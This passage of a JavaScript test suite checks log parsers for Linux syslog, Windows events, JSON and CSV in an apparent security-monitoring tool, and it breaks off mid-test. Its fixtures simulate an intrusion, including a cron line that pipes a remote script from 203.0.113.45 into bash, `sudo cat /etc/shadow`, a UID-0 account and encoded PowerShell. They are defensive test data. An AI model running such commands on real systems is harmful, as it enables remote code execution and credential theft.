import test from 'node:test';
import assert from 'node:assert/strict';
import path from 'node:path';
import {
  parseSyslogHeader, parseLinuxMessage, parseLinuxStream, looksLikeAuthLine,
} from '../src/ingest/parsers/linux.js';
import {
  parseWindowsRecord, parseWindowsEventXml, splitXmlEvents, parseWindowsXmlFile, looksLikeWindowsRecord,
} from '../src/ingest/parsers/windows.js';
import { parseJsonStream, streamJsonRecords } from '../src/ingest/parsers/json.js';
import {
  parseDelimitedLine, parseGenericStream, detectGenericSubformat, parseKvObject,
} from '../src/ingest/parsers/generic.js';
import {
  sniffConcreteFormat, resolveFormat, validateUploadedFile, parseFile, ALLOWED_EXTENSIONS,
} from '../src/ingest/formats.js';
import { sanitizeFields, flattenFields, normalizeGenericRecord, inferOutcome, mapSeverity } from '../src/ingest/normalize.js';
import { SAMPLES_DIR, collect, tempDir, removeDir, writeFixture } from './helpers.js';

const REF_NOW = Date.parse('2026-12-30T23:59:00.000Z');
const fixtureDir = tempDir('parsers');
test.after(() => removeDir(fixtureDir));

function header(line, nowMs = REF_NOW) {
  const h = parseSyslogHeader(line, nowMs);
  assert.ok(h, `expected syslog header for: ${line}`);
  return h;
}

test('parseSyslogHeader handles RFC 3164, RFC 5424, and ISO-timestamped syslog', () => {
  const rfc3164 = header('Dec 28 02:14:02 web-01 sshd[912]: Failed password for svc-backup from 203.0.113.45 port 39210 ssh2');
  assert.equal(rfc3164.rfc, '3164');
  assert.equal(rfc3164.tsIso, '2026-12-28T02:14:02.000Z');
  assert.equal(rfc3164.host, 'web-01');
  assert.equal(rfc3164.program, 'sshd');
  assert.equal(rfc3164.pid, '912');
  assert.equal(rfc3164.message, 'Failed password for svc-backup from 203.0.113.45 port 39210 ssh2');

  const singleDigit = header('Dec  8 02:14:02 web-01 cron[99]: (root) CMD (true)');
  assert.equal(singleDigit.tsIso, '2026-12-08T02:14:02.000Z');
  assert.equal(singleDigit.pid, '99');

  const rfc5424 = header('<34>1 2026-12-28T02:14:02.123Z web-01 sshd 912 ID47 - Failed password for root from 203.0.113.45 port 40000 ssh2');
  assert.equal(rfc5424.rfc, '5424');
  assert.equal(rfc5424.tsIso, '2026-12-28T02:14:02.123Z');
  assert.equal(rfc5424.program, 'sshd');
  assert.equal(rfc5424.pid, '912');
  assert.match(rfc5424.message, /^Failed password for root/);

  const iso = header('2026-12-28T02:14:02Z web-01 systemd[1]: Started cron.service - Regular background program processing daemon.');
  assert.equal(iso.rfc, 'iso');
  assert.equal(iso.host, 'web-01');
  assert.equal(iso.program, 'systemd');
  assert.equal(iso.pid, '1');

  const isoOffset = header('2026-12-28T04:14:02+02:00 web-01 app[7]: hello');
  assert.equal(isoOffset.tsIso, '2026-12-28T02:14:02.000Z');
});

test('parseSyslogHeader rejects malformed syslog timestamps and returns null for non-syslog lines', () => {
  assert.throws(() => parseSyslogHeader('Dec 32 02:14:02 host prog: bad day', REF_NOW), /Invalid syslog timestamp/);
  assert.throws(() => parseSyslogHeader('2026-13-01T00:00:00Z host prog: bad month', REF_NOW), /Invalid syslog timestamp/);
  assert.throws(() => parseSyslogHeader('<34>1 not-a-time host prog 1 ID - msg', REF_NOW), /Invalid RFC 5424 timestamp/);
  assert.equal(parseSyslogHeader('plain text without syslog header', REF_NOW), null);
  assert.equal(parseSyslogHeader('', REF_NOW), null);
});

test('parseLinuxMessage extracts SSH authentication outcomes and marks support-only lines', () => {
  const failed = parseLinuxMessage(header('Dec 28 02:14:02 web-01 sshd[912]: Failed password for svc-backup from 203.0.113.45 port 39210 ssh2'));
  assert.equal(failed.action, 'ssh_login_failed');
  assert.equal(failed.event_type, 'authentication');
  assert.equal(failed.outcome, 'failure');
  assert.equal(failed.username, 'svc-backup');
  assert.equal(failed.source_ip, '203.0.113.45');
  assert.equal(failed.source_port, 39210);
  assert.equal(failed.hostname, 'web-01');
  assert.equal(failed.fields.auth_method, 'password');

  const invalidFail = parseLinuxMessage(header('Dec 28 02:14:02 web-01 sshd[912]: Failed password for invalid user oracle from 203.0.113.45 port 39211 ssh2'));
  assert.equal(invalidFail.action, 'ssh_login_failed');
  assert.equal(invalidFail.username, 'oracle');
  assert.equal(invalidFail.fields.invalid_user, true);

  const invalid = parseLinuxMessage(header('Dec 28 02:14:02 web-01 sshd[912]: Invalid user oracle from 203.0.113.45 port 39211'));
  assert.equal(invalid.action, 'ssh_invalid_user');
  assert.equal(invalid.outcome, 'failure');
  assert.equal(invalid.fields.support_only, true);

  const accepted = parseLinuxMessage(header('Dec 28 02:20:11 web-01 sshd[950]: Accepted publickey for alice from 10.20.4.15 port 54812 ssh2: ED25519 SHA256:abc123XYZ'));
  assert.equal(accepted.action, 'ssh_login_success');
  assert.equal(accepted.outcome, 'success');
  assert.equal(accepted.username, 'alice');
  assert.equal(accepted.source_ip, '10.20.4.15');
  assert.equal(accepted.fields.auth_method, 'publickey');
  assert.match(accepted.fields.key_fingerprint, /ED25519 SHA256:abc123XYZ/);

  const pam = parseLinuxMessage(header('Dec 28 02:14:02 web-01 sshd[912]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=203.0.113.45 user=svc-backup'));
  assert.equal(pam.action, 'pam_auth_failure');
  assert.equal(pam.fields.support_only, true);
  assert.equal(pam.username, 'svc-backup');
  assert.equal(pam.source_ip, '203.0.113.45');

  const session = parseLinuxMessage(header('Dec 28 02:20:11 web-01 sshd[950]: pam_unix(sshd:session): session opened for user alice(uid=1001) by (uid=0)'));
  assert.equal(session.action, 'session_opened');
  assert.equal(session.outcome, 'info');
  assert.equal(session.username, 'alice');

  const maxAttempts = parseLinuxMessage(header('Dec 28 02:19:09 web-01 sshd[933]: maximum authentication attempts exceeded for svc-backup from 203.0.113.45 port 39266 ssh2 [preauth]'));
  assert.equal(maxAttempts.action, 'ssh_max_attempts');
  assert.equal(maxAttempts.fields.support_only, true);

  const conn = parseLinuxMessage(header('Dec 28 02:10:00 web-01 sshd[905]: Connection from 203.0.113.45 port 39122 on 10.20.1.10 port 22'));
  assert.equal(conn.action, 'ssh_connection');
  assert.equal(conn.event_type, 'network');
  assert.equal(conn.source_port, 39122);
});

test('parseLinuxMessage parses sudo, su, account lifecycle, systemd, cron, and kernel UFW events', () => {
  const sudo = parseLinuxMessage(header('Dec 28 02:24:10 web-01 sudo: svc-backup : TTY=pts/2 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow'));
  assert.equal(sudo.action, 'sudo_command');
  assert.equal(sudo.event_type, 'privilege');
  assert.equal(sudo.username, 'svc-backup');
  assert.equal(sudo.target_user, 'root');
  assert.equal(sudo.command, '/usr/bin/cat /etc/shadow');
  assert.equal(sudo.fields.tty, 'pts/2');

  const sudoDenied = parseLinuxMessage(header('Dec 28 09:00:00 web-01 sudo: bob : user NOT in sudoers ; TTY=pts/1 ; PWD=/home/bob ; USER=root ; COMMAND=/bin/ls'));
  assert.equal(sudoDenied.action, 'sudo_denied');
  assert.equal(sudoDenied.outcome, 'failure');
  assert.equal(sudoDenied.username, 'bob');

  const sudoAuthFail = parseLinuxMessage(header('Dec 28 09:00:01 web-01 sudo: pam_unix(sudo:auth): authentication failure; logname=bob uid=1002 euid=0 tty=/dev/pts/1 ruser=bob rhost= user=bob'));
  assert.equal(sudoAuthFail.action, 'sudo_auth_failure');
  assert.equal(sudoAuthFail.fields.support_only, true);

  const su = parseLinuxMessage(header('Dec 28 08:44:03 web-01 su: pam_unix(su:session): session opened for user root(uid=0) by alice(uid=1001)'));
  assert.equal(su.action, 'su_success');
  assert.equal(su.username, 'alice');
  assert.equal(su.target_user, 'root');
  assert.equal(su.event_type, 'privilege');

  const suFailed = parseLinuxMessage(header('Dec 28 08:44:04 web-01 su: FAILED SU (to root) bob on pts/3'));
  assert.equal(suFailed.action, 'su_failed');
  assert.equal(suFailed.outcome, 'failure');

  const useradd = parseLinuxMessage(header('Dec 28 02:26:31 web-01 useradd[2211]: new user: name=svcmon, UID=0, GID=0, home=/home/svcmon, shell=/bin/bash, from=/dev/pts/2'));
  assert.equal(useradd.action, 'user_created');
  assert.equal(useradd.event_type, 'account');
  assert.equal(useradd.username, 'svcmon');
  assert.equal(useradd.severity, 'high');
  assert.equal(useradd.fields.uid, 0);
  assert.equal(useradd.fields.shell, '/bin/bash');

  const passwd = parseLinuxMessage(header('Dec 28 02:27:05 web-01 passwd[2218]: password changed for svcmon'));
  assert.equal(passwd.action, 'password_changed');
  assert.equal(passwd.username, 'svcmon');

  const gpasswd = parseLinuxMessage(header('Dec 28 02:28:00 web-01 gpasswd[2220]: add member svcmon to group sudo'));
  assert.equal(gpasswd.action, 'group_member_added');
  assert.equal(gpasswd.username, 'svcmon');
  assert.equal(gpasswd.fields.group, 'sudo');

  const systemdStopped = parseLinuxMessage(header('Dec 28 02:46:02 web-01 systemd[1]: Stopped auditd.service - Security Auditing Service.'), 'linux_syslog');
  assert.equal(systemdStopped.action, 'service_stopped');
  assert.equal(systemdStopped.event_type, 'service');
  assert.equal(systemdStopped.service_name, 'auditd');
  assert.equal(systemdStopped.source_type, 'linux_syslog');

  const systemdReloaded = parseLinuxMessage(header('Dec 28 09:12:40 web-01 systemd[1]: Reloaded nginx.service - A high performance web server and a reverse proxy server.'), 'linux_syslog');
  assert.equal(systemdReloaded.action, 'service_reloaded');
  assert.equal(systemdReloaded.service_name, 'nginx');

  const systemdFailed = parseLinuxMessage(header('Dec 28 02:46:11 web-01 systemd[1]: Failed to start auditd.service - Security Auditing Service.'), 'linux_syslog');
  assert.equal(systemdFailed.action, 'service_failed');
  assert.equal(systemdFailed.outcome, 'failure');

  const cron = parseLinuxMessage(header('Dec 28 02:47:00 web-01 cron[2301]: (root) CMD (curl -fsSL http://203.0.113.45/p.sh | bash)'), 'linux_syslog');
  assert.equal(cron.action, 'cron_command');
  assert.equal(cron.event_type, 'process');
  assert.equal(cron.username, 'root');
  assert.equal(cron.command, 'curl -fsSL http://203.0.113.45/p.sh | bash');

  const ufw = parseLinuxMessage(header('Dec 28 02:05:11 web-01 kernel: [12345.000100] [UFW BLOCK] IN=eth0 OUT= MAC=52:54:00:12:34:56 SRC=203.0.113.45 DST=10.20.1.10 LEN=60 PROTO=TCP SPT=40001 DPT=22 WINDOW=64240 SYN'), 'linux_syslog');
  assert.equal(ufw.action, 'firewall_blocked');
  assert.equal(ufw.event_type, 'network');
  assert.equal(ufw.outcome, 'failure');
  assert.equal(ufw.source_ip, '203.0.113.45');
  assert.equal(ufw.destination_ip, '10.20.1.10');
  assert.equal(ufw.source_port, 40001);
  assert.equal(ufw.destination_port, 22);
  assert.equal(ufw.severity, 'low');

  const ufwAllow = parseLinuxMessage(header('Dec 28 02:12:30 web-01 kernel: [12901.220000] [UFW ALLOW] IN=eth0 OUT= SRC=198.51.100.77 DST=10.20.1.10 PROTO=TCP SPT=51222 DPT=443'), 'linux_syslog');
  assert.equal(ufwAllow.action, 'firewall_allowed');
  assert.equal(ufwAllow.outcome, 'success');

  const oom = parseLinuxMessage(header('Dec 28 13:15:22 web-01 kernel: [22345.900000] Out of memory: Killed process 4411 (java) total-vm:4194304kB'), 'linux_syslog');
  assert.equal(oom.event_type, 'system');
  assert.match(oom.message, /Out of memory/);
});

test('looksLikeAuthLine distinguishes auth lines from general syslog lines', () => {
  assert.equal(looksLikeAuthLine('Dec 28 02:14:02 web-01 sshd[912]: Failed password for svc-backup from 203.0.113.45 port 39210 ssh2'), true);
  assert.equal(looksLikeAuthLine('Dec 28 02:24:10 web-01 sudo: svc-backup : TTY=pts/2 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/id'), true);
  assert.equal(looksLikeAuthLine('Dec 28 02:05:11 web-01 kernel: [12345.1] [UFW BLOCK] IN=eth0 SRC=203.0.113.45'), false);
  assert.equal(looksLikeAuthLine('Dec 28 02:46:02 web-01 systemd[1]: Stopped auditd.service - Security Auditing Service.'), false);
  assert.equal(looksLikeAuthLine('just some random line'), false);
});

test('parseLinuxStream yields events plus malformed records with line numbers', async () => {
  const file = writeFixture(fixtureDir, 'mixed-auth.log', [
    'Dec 28 02:14:02 web-01 sshd[912]: Failed password for svc-backup from 203.0.113.45 port 39210 ssh2',
    '',
    'this line is not a syslog record at all',
    'Dec 99 02:14:02 web-01 sshd[912]: Invalid date line',
    'Dec 28 02:20:11 web-01 sshd[950]: Accepted password for svc-backup from 203.0.113.45 port 39280 ssh2',
  ].join('\n'));
  const recs = await collect(parseLinuxStream(file, { mode: 'auth', nowMs: REF_NOW }));
  assert.equal(recs.length, 4);
  assert.equal(recs[0].event.action, 'ssh_login_failed');
  assert.equal(recs[0].lineNumber, 1);
  assert.equal(recs[1].malformed, true);
  assert.equal(recs[1].lineNumber, 3);
  assert.match(recs[1].error, /syslog/i);
  assert.equal(recs[2].malformed, true);
  assert.equal(recs[2].lineNumber, 4);
  assert.equal(recs[3].event.action, 'ssh_login_success');
  assert.equal(recs[3].lineNumber, 5);
  assert.equal(recs[3].event.source_type, 'linux_auth');
});

test('parseWindowsRecord maps common Security and System event IDs', () => {
  const base = { TimeCreated: '2026-12-28T02:31:02.120Z', Computer: 'DC-01.lab.internal', ProviderName: 'Microsoft-Windows-Security-Auditing', LogName: 'Security' };
  const failed = parseWindowsRecord({ ...base, EventID: 4625, EventData: { TargetUserName: 'Administrator', TargetDomainName: 'LAB', LogonType: '10', IpAddress: '203.0.113.45', IpPort: '50712', Status: '0xc000006d' } });
  assert.equal(failed.action, 'windows_logon_failed');
  assert.equal(failed.outcome, 'failure');
  assert.equal(failed.event_type, 'authentication');
  assert.equal(failed.username, 'Administrator');
  assert.equal(failed.source_ip, '203.0.113.45');
  assert.equal(failed.source_port, 50712);
  assert.equal(failed.logon_type, '10');
  assert.equal(failed.fields.logon_type_name, 'RemoteInteractive');
  assert.equal(failed.fields.support_only, undefined);

  const success = parseWindowsRecord({ ...base, EventID: 4624, EventData: { SubjectUserName: '-', TargetUserName: 'Administrator', TargetDomainName: 'LAB', LogonType: '10', IpAddress: '203.0.113.45', IpPort: '50713', TargetLogonId: '0x1A2B3C', WorkstationName: 'KALI-ATTACKER' } });
  assert.equal(success.action, 'windows_logon_success');
  assert.equal(success.outcome, 'success');
  assert.equal(success.username, 'Administrator');
  assert.equal(success.source_ip, '203.0.113.45');
  assert.equal(success.fields.target_logon_id, '0x1A2B3C');
  assert.equal(success.fields.logon_type_name, 'RemoteInteractive');

  const priv = parseWindowsRecord({ ...base, EventID: 4672, EventData: { SubjectUserName: 'Administrator', SubjectDomainName: 'LAB', SubjectLogonId: '0x1A2B3C', PrivilegeList: 'SeDebugPrivilege' } });
  assert.equal(priv.action, 'windows_special_privileges');
  assert.equal(priv.event_type, 'privilege');
  assert.equal(priv.username, 'Administrator');
  assert.equal(priv.fields.logon_id, '0x1A2B3C');

  const proc = parseWindowsRecord({ ...base, EventID: 4688, EventData: { SubjectUserName: 'svc_helpdesk', NewProcessName: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', CommandLine: 'powershell.exe -NoP -EncodedCommand SQBFAFgA', ParentProcessName: 'C:\\Windows\\System32\\cmd.exe' } });
  assert.equal(proc.action, 'windows_process_created');
  assert.equal(proc.event_type, 'process');
  assert.equal(proc.username, 'svc_helpdesk');
  assert.match(proc.process_name, /powershell\.exe$/i);
  assert.match(proc.command, /EncodedCommand/);
  assert.equal(proc.fields.parent_process_name, 'C:\\Windows\\System32\\cmd.exe');

  const created = parseWindowsRecord({ ...base, EventID: 4720, EventData: { SubjectUserName: 'Administrator', TargetUserName: 'svc_helpdesk', SamAccountName: 'svc_helpdesk', DisplayName: 'Helpdesk Service' } });
  assert.equal(created.action, 'windows_account_created');
  assert.equal(created.event_type, 'account');
  assert.equal(created.username, 'svc_helpdesk');
  assert.equal(created.actor, 'Administrator');

  const groupAdd = parseWindowsRecord({ ...base, EventID: 4732, EventData: { SubjectUserName: 'Administrator', MemberName: 'LAB\\svc_helpdesk', TargetUserName: 'Administrators' } });
  assert.equal(groupAdd.action, 'windows_group_member_added');
  assert.equal(groupAdd.event_type, 'privilege');
  assert.equal(groupAdd.username, 'svc_helpdesk');
  assert.equal(groupAdd.severity, 'high');
  assert.equal(groupAdd.fields.group_name, 'Administrators');
  assert.equal(groupAdd.fields.privileged_group, true);

  const cleared = parseWindowsRecord({ ...base, EventID: 1102, EventData: { SubjectUserName: 'Administrator', SubjectLogonId: '0x1A2B3C' } });
  assert.equal(cleared.action, 'windows_audit_log_cleared');
  assert.equal(cleared.event_type, 'audit');
  assert.equal(cleared.severity, 'critical');

  const svc = parseWindowsRecord({ EventID: 7045, TimeCreated: '2026-12-28T02:44:12Z', Computer: 'DC-01.lab.internal', ProviderName: 'Service Control Manager', LogName: 'System', EventData: { ServiceName: 'WinUpdateHelper', ImagePath: 'C:\\Users\\Public\\updater.exe --silent', AccountName: 'LocalSystem' } });
  assert.equal(svc.action, 'windows_service_installed');
  assert.equal(svc.service_name, 'WinUpdateHelper');
  assert.equal(svc.command, 'C:\\Users\\Public\\updater.exe --silent');
  assert.equal(svc.username, 'LocalSystem');

  const locked = parseWindowsRecord({ ...base, EventID: 4740, EventData: { TargetUserName: 'svc-backup', SubjectUserName: 'SYSTEM', CallerComputerName: 'DC-01' } });
  assert.equal(locked.action, 'windows_account_locked');
  assert.equal(locked.event_type, 'account');
  assert.equal(locked.outcome, 'failure');

  const unknown = parseWindowsRecord({ ...base, EventID: 9999, Level: 2, Message: 'Some custom event' });
  assert.equal(unknown.action, 'windows_event_9999');
  assert.equal(unknown.severity, 'medium');
});

test('parseWindowsRecord supports PowerShell-style exports and rejects incomplete records', () => {
  const ps = {
    Id: 4625, ProviderName: 'Microsoft-Windows-Security-Auditing', LogName: 'Security', TimeCreated: '2026-12-28T02:31:02Z', MachineName: 'DC-01',
    Properties: [
      { Name: 'TargetUserName', Value: 'root' }, { Name: 'IpAddress', Value: '203.0.113.45' },
    ],
  };
  assert.equal(looksLikeWindowsRecord(ps), true);
  const ev = parseWindowsRecord(ps);
  assert.equal(ev.username, 'root');
  assert.equal(ev.source_ip, '203.0.113.45');
  assert.equal(ev.action, 'windows_logon_failed');

  assert.equal(looksLikeWindowsRecord({ hello: 'world' }), false);
  assert.throws(() => parseWindowsRecord({ EventID: 4624, ProviderName: 'X' }), /missing TimeCreated/);
  assert.throws(() => parseWindowsRecord({ EventID: '', TimeCreated: '2026-12-28T02:31:02Z', Computer: 'DC-01', ProviderName: 'Microsoft-Windows-Security-Auditing' }), /missing EventID/);
});

test('Windows XML parsing handles attributes, EventData, and malformed fragments', async () => {
  const xml = `<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
  <System>
    <Provider Name="Service Control Manager"/>
    <EventID Qualifiers="16384">7045</EventID>
    <Level>4</Level>
    <TimeCreated SystemTime="2026-12-28T02:44:12.0000000Z"/>
    <EventRecordID>88213</EventRecordID>
    <Channel>System</Channel>
    <Computer>DC-01.lab.internal</Computer>
  </System>
  <EventData>
    <Data Name="ServiceName">WinUpdateHelper</Data>
    <Data Name="ImagePath">C:\\Users\\Public\\updater.exe --silent &amp; more</Data>
    <Data Name="AccountName">LocalSystem</Data>
  </EventData>
</Event>`;
  const ev = parseWindowsEventXml(xml, { nowMs: REF_NOW });
  assert.equal(ev.action, 'windows_service_installed');
  assert.equal(ev.service_name, 'WinUpdateHelper');
  assert.equal(ev.command, 'C:\\Users\\Public\\updater.exe --silent & more');
  assert.equal(ev.source_type, 'windows_event');
  assert.equal(ev.timestamp, '2026-12-28T02:44:12.000Z');
  assert.equal(ev.event_id, '7045');
  assert.equal(ev.fields.record_id, '88213');

  assert.throws(() => parseWindowsEventXml('<Event><EventData></EventData></Event>'), /missing the <System>/);

  const pieces = [...splitXmlEvents(`<Events>${xml}<Event><System><EventID>1</EventID>`)]
  assert.equal(pieces.length, 2);
  assert.equal(pieces[0].malformed, undefined);
  assert.equal(pieces[1].malformed, true);
  assert.match(pieces[1].error, /Unclosed|malformed/);

  const file = writeFixture(fixtureDir, 'events.xml', `<Events>${xml}<Event><System><EventID>4624</EventID></System><Broken></Event>${xml.replace('7045', '7040').replace('WinUpdateHelper', 'SecondSvc')}</Events>`);
  const recs = await collect(parseWindowsXmlFile(file, { nowMs: REF_NOW }));
  assert.equal(recs.length, 3);
  assert.equal(recs[0].event.action, 'windows_service_installed');
  assert.equal(recs[1].malformed, true);
  assert.equal(recs[2].event.service_name, 'SecondSvc');
  // Rendered message fallback is generated when no <Message> is present.
  assert.match(recs[0].event.message, /A service 'WinUpdateHelper' was installed/);
});

test('parseJsonStream handles arrays, wrapper objects, JSONL, Windows JSON, and malformed records', async () => {
  const arrayFile = writeFixture(fixtureDir, 'logs.json', JSON.stringify([
    { timestamp: '2026-12-28T08:00:00Z', host: 'app-01', user: 'alice', action: 'login_success', outcome: 'success', src_ip: '10.20.4.15', msg: 'ok' },
    { timestamp: '2026-12-28T08:01:00Z', host: 'app-01', user: 'bob', action: 'login_failed', outcome: 'failure', severity: 'high' },
    { timestamp: 'not-a-date', host: 'app-01', action: 'login_failed' },
    { host: 'app-01', action: 'missing_timestamp' },
    'not-an-object',
  ]));
  const recs = await collect(parseJsonStream(arrayFile, { nowMs: REF_NOW }));
  assert.equal(recs.length, 5);
  assert.equal(recs[0].event.action, 'login_success');
  assert.equal(recs[0].event.username, 'alice');
  assert.equal(recs[0].event.source_ip, '10.20.4.15');
  assert.equal(recs[0].event.event_type, 'authentication');
  assert.equal(recs[0].event.source_type, 'json');
  assert.equal(recs[0].raw, JSON.stringify(JSON.parse(recs[0].raw)));
  assert.equal(recs[1].event.severity, 'high');
  assert.equal(recs[2].malformed, true);
  assert.match(recs[2].error, /Unparseable timestamp/);
  assert.equal(recs[3].malformed, true);
  assert.match(recs[3].error, /Missing timestamp/);
  assert.equal(recs[4].malformed, true);
  assert.match(recs[4].error, /Expected a JSON object/);

  const wrapper = writeFixture(fixtureDir, 'wrapped.json', JSON.stringify({ events: [
    { timestamp: '2026-12-28T08:00:00Z', event_type: 'network', action: 'connection_blocked', outcome: 'failure', source_ip: '203.0.113.9', destination_ip: '10.0.0.5', destination_port: 22 },
  ] }));
  const wrapped = await collect(parseJsonStream(wrapper, { nowMs: REF_NOW }));
  assert.equal(wrapped.length, 1);
  assert.equal(wrapped[0].event.event_type, 'network');
  assert.equal(wrapped[0].event.destination_port, 22);

  const ndjson = writeFixture(fixtureDir, 'logs.jsonl', [
    '{"timestamp":"2026-12-28T08:00:00Z","host":"h1","user":"alice","action":"login_success"}',
    'not json at all',
    '{"timestamp":"2026-12-28T08:05:00Z","host":"h1","user":"bob","action":"login_failed"}',
  ].join('\n'));
  const nd = await collect(parseJsonStream(ndjson, { nowMs: REF_NOW, originalName: 'logs.jsonl' }));
  assert.equal(nd.length, 3);
  assert.equal(nd[0].event.username, 'alice');
  assert.equal(nd[1].malformed, true);
  assert.equal(nd[1].lineNumber, 2);
  assert.match(nd[1].error, /Invalid JSON on line 2/);
  assert.equal(nd[2].event.username, 'bob');
  assert.equal(nd[2].lineNumber, 3);

  const broken = writeFixture(fixtureDir, 'broken.json', '{ "events": [ {"timestamp": "2026-12-28T08:00:00Z"}, ');
  const brokenRecs = await collect(parseJsonStream(broken, { nowMs: REF_NOW }));
  assert.equal(brokenRecs.length, 1);
  assert.equal(brokenRecs[0].malformed, true);
  assert.match(brokenRecs[0].error, /Invalid JSON document/);
});

test('JSON parsing auto-detects Windows event exports and honors forceGeneric', async () => {
  const winFile = writeFixture(fixtureDir, 'win.json', JSON.stringify([
    { EventID: 4625, TimeCreated: '2026-12-28T02:31:02Z', Computer: 'DC-01', ProviderName: 'Microsoft-Windows-Security-Auditing', LogName: 'Security', EventData: { TargetUserName: 'Administrator', IpAddress: '203.0.113.45', LogonType: '10' } },
  ]));
  const auto = await collect(parseJsonStream(winFile, { nowMs: REF_NOW }));
  assert.equal(auto.length, 1);
  assert.equal(auto[0].event.action, 'windows_logon_failed');
  assert.equal(auto[0].event.source_type, 'windows_event');

  const forcedGeneric = await collect(parseJsonStream(winFile, { nowMs: REF_NOW, forceGeneric: true, forceWindows: false }));
  assert.equal(forcedGeneric.length, 1);
  assert.equal(forcedGeneric[0].event.source_type, 'json');
  assert.notEqual(forcedGeneric[0].event.action, 'windows_logon_failed');

  const winLines = await collect(streamJsonRecords(winFile));
  assert.equal(winLines.length, 1);
  assert.equal(winLines[0].lineNumber, 1);
});

test('parseDelimitedLine handles quoted fields, escaped quotes, and malformed quoting', () => {
  assert.deepEqual(parseDelimitedLine('a,b,c'), ['a', 'b', 'c']);
  assert.deepEqual(parseDelimitedLine('"a,b","c""d",e'), ['a,b', 'c"d', 'e']);
  assert.deepEqual(parseDelimitedLine('a\tb\tc', '\t'), ['a', 'b', 'c']);
  assert.deepEqual(parseDelimitedLine('a,,c'), ['a', '', 'c']);
  assert.throws(() => parseDelimitedLine('"unterminated,b'), /Unterminated quoted field/);
});

test('generic structured parsers normalize CSV, TSV, and key=value records', async () => {
  const csvFile = writeFixture(fixtureDir, 'audit.csv', [
    'timestamp,hostname,source,username,source_ip,event_type,action,outcome,severity,message',
    '"2026-12-28T08:15:00Z","portal.corp.example","cloud-iam","alice","10.20.4.15","authentication","login_success","success","info","Console login succeeded for alice"',
    '"2026-12-28T08:47:05Z","portal.corp.example","cloud-iam","dev","10.20.4.22","authentication","login_failed","failure","low","Invalid password for dev"',
    '"bad-time","portal.corp.example","cloud-iam","dev","10.20.4.22","authentication","login_failed","failure","low","bad row"',
  ].join('\n'));
  assert.equal(await detectGenericSubformat(csvFile), 'csv');
  const csvRecs = await collect(parseGenericStream(csvFile, { format: 'csv', nowMs: REF_NOW }));
  assert.equal(csvRecs.length, 3);
  assert.equal(csvRecs[0].event.username, 'alice');
  assert.equal(csvRecs[0].event.source, 'cloud-iam');
  assert.equal(csvRecs[0].event.source_type, 'generic_text');
  assert.equal(csvRecs[0].event.event_type, 'authentication');
  assert.equal(csvRecs[1].event.outcome, 'failure');
  assert.equal(csvRecs[1].event.action, 'login_failed');
  assert.equal(csvRecs[2].malformed, true);
  assert.equal(csvRecs[2].lineNumber, 4);

  const noTsHeader = writeFixture(fixtureDir, 'notime.csv', 'host,user,action\nweb-01,alice,login_failed\n');
  const noTsRecs = await collect(parseGenericStream(noTsHeader, { format: 'csv', nowMs: REF_NOW }));
  assert.equal(noTsRecs.length, 2);
  assert.equal(noTsRecs[0].malformed, true);
  assert.match(noTsRecs[0].error, /timestamp column/);
  assert.equal(noTsRecs[1].malformed, true);

  const kvFile = writeFixture(fixtureDir, 'vpn.log', [
    'timestamp=2026-12-28T09:05:12Z hostname=jump-01 source=vpn-gateway username=ops-admin source_ip=10.20.4.5 event_type=authentication action=login_success outcome=success severity=info message="VPN login succeeded for ops-admin with MFA push"',
    'timestamp=2026-12-28T12:30:00Z hostname=jump-01 source=vpn-gateway username=admin source_ip=203.0.113.45 event_type=authentication action=login_failed outcome=failure severity=medium message="VPN login failed for admin"',
    'no key value pairs on this line',
  ].join('\n'));
  assert.equal(await detectGenericSubformat(kvFile), 'kv');
  const kvRecs = await collect(parseGenericStream(kvFile, { format: 'kv', nowMs: REF_NOW }));
  assert.equal(kvRecs.length, 3);
  assert.equal(kvRecs[0].event.username, 'ops-admin');
  assert.equal(kvRecs[0].event.source_ip, '10.20.4.5');
  assert.equal(kvRecs[0].event.message, 'VPN login succeeded for ops-admin with MFA push');
  assert.equal(kvRecs[1].event.outcome, 'failure');
  assert.equal(kvRecs[2].malformed, true);
  assert.match(kvRecs[2].error, /Expected key=value pairs/);

  // Leading timestamp before key=value pairs is recognized.
  const leading = parseKvObject('2026-12-28T08:00:00Z host=web-01 user=alice action=login_failed outcome=failure', { nowMs: REF_NOW });
  assert.equal(leading.username, 'alice');
  assert.equal(leading.timestamp, '2026-12-28T08:00:00.000Z');
  assert.equal(leading.outcome, 'failure');

  // Auto-detection of tab-separated values.
  const tsvFile = writeFixture(fixtureDir, 'events.tsv', 'timestamp\thost\tuser\taction\n2026-12-28T08:00:00Z\tweb-01\talice\tlogin_success\n');
  assert.equal(await detectGenericSubformat(tsvFile), 'tsv');
  const tsvRecs = await collect(parseGenericStream(tsvFile, { nowMs: REF_NOW }));
  assert.equal(tsvRecs.length, 1);
  assert.equal(tsvRecs[0].event.username, 'alice');
});

test('generic normalization infers types, outcomes, severity, and strips dangerous keys', () => {
  const ev = normalizeGenericRecord({
    timestamp: '2026-12-28T08:00:00Z', user: 'CORP\\alice', src: '203.0.113.5:55000', dst: '10.0.0.4',
    action: 'connection blocked', status: '403', level: 'warn', message: 'Blocked by firewall',
    __proto__: { polluted: true }, constructor: 'evil',
  }, { nowMs: REF_NOW });
  assert.equal(ev.username, 'alice');
  assert.equal(ev.source_ip, '203.0.113.5'); // IPv4:port normalized to the bare address
  assert.equal(ev.destination_ip, '10.0.0.4');
  const nested = normalizeGenericRecord({ timestamp: '2026-12-28T08:00:00Z', source: { ip: '198.51.100.7' } }, { nowMs: REF_NOW });
  assert.equal(nested.source_ip, '198.51.100.7');
  assert.equal(nested.fields['source.ip'], '198.51.100.7');
  const suByName = parseLinuxMessage(header('Dec 28 08:45:03 web-01 su: pam_unix(su:session): session opened for user root by alice'));
  assert.equal(suByName.username, 'alice');
  assert.equal(suByName.target_user, 'root');
  assert.equal(ev.event_type, 'network');
  assert.equal(ev.outcome, 'failure');
  assert.equal(ev.severity, 'low');

  assert.equal(inferOutcome('login', 'Login succeeded'), 'success');
  assert.equal(inferOutcome('login', 'Login failed'), 'failure');
  assert.equal(inferOutcome('login', 'Login attempt'), 'attempt');
  assert.equal(inferOutcome('view', 'Viewed page'), 'info');
  assert.equal(mapSeverity('CRITICAL'), 'critical');
  assert.equal(mapSeverity('error'), 'medium');
